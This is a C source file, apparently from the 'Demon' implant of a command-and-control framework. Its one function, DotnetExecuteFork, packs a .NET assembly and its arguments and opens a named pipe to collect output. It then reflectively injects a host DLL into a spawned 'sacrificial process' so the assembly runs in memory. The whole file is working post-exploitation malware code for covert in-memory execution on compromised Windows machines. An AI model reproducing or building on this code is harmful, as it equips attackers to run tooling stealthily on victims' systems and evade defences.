#include <Demon.h>

#include <core/MiniStd.h>
#include <core/DotnetFork.h>
#include <core/Dotnet.h>
#include <inject/Inject.h>

BOOL DotnetExecuteFork(
    BUFFER PipeName,
    BUFFER AppDomain,
    BUFFER NetVersion,
    BUFFER Assembly,
    BUFFER Arguments,
    PVOID  HostDll,
    DWORD  HostDllSize,
    PVOID  DllLdr,
    DWORD  DllLdrSize
)
{
    PDOTNET_FORK_PARAMS Params     = NULL;
    PBYTE                 Cursor     = NULL;
    SIZE_T                PackSize   = 0;
    INJECTION_CTX         InjCtx     = { 0 };
    DWORD                 Result     = 0;

    if ( ! HostDll || ! HostDllSize || ! DllLdr || ! DllLdrSize )
        return FALSE;

    if ( ! Assembly.Buffer || ! Assembly.Length || ! PipeName.Buffer )
        return FALSE;

    PackSize = sizeof( DOTNET_FORK_PARAMS ) + Assembly.Length + Arguments.Length;
    Params   = MmHeapAlloc( PackSize );
    if ( ! Params )
        return FALSE;

    MemZero( Params, PackSize );
    MemCopy( Params->PipeName, PipeName.Buffer, PipeName.Length < sizeof( Params->PipeName ) ? PipeName.Length : sizeof( Params->PipeName ) - sizeof( WCHAR ) );
    MemCopy( Params->AppDomain, AppDomain.Buffer, AppDomain.Length < sizeof( Params->AppDomain ) ? AppDomain.Length : sizeof( Params->AppDomain ) - sizeof( WCHAR ) );
    MemCopy( Params->NetVersion, NetVersion.Buffer, NetVersion.Length < sizeof( Params->NetVersion ) ? NetVersion.Length : sizeof( Params->NetVersion ) - sizeof( WCHAR ) );
    Params->AssemblySize   = Assembly.Length;
    Params->ArgumentLength = Arguments.Length;

    Cursor = ( PBYTE ) Params + sizeof( DOTNET_FORK_PARAMS );
    MemCopy( Cursor, Assembly.Buffer, Assembly.Length );
    Cursor += Assembly.Length;
    if ( Arguments.Length > 0 )
        MemCopy( Cursor, Arguments.Buffer, Arguments.Length );

    Instance->Dotnet->Pipe = Instance->Win32.CreateNamedPipeW(
        Params->PipeName,
        PIPE_ACCESS_INBOUND | FILE_FLAG_FIRST_PIPE_INSTANCE,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1,
        0x10000 * 5,
        0x10000 * 5,
        0,
        NULL
    );

    if ( ! Instance->Dotnet->Pipe )
    {
        MmHeapFree( Params );
        return FALSE;
    }

    Result = DllSpawnReflective( DllLdr, DllLdrSize, HostDll, HostDllSize, Params, PackSize, &InjCtx );
    if ( Result != 0 )
    {
        SysNtClose( Instance->Dotnet->Pipe );
        Instance->Dotnet->Pipe = NULL;
        MmHeapFree( Params );
        return FALSE;
    }

    Instance->Dotnet->SacrificialProcess = InjCtx.hProcess;
    Instance->Dotnet->SacrificialPid     = InjCtx.ProcessID;
    Instance->Dotnet->Invoked            = TRUE;

    MmHeapFree( Params );
    return TRUE;
}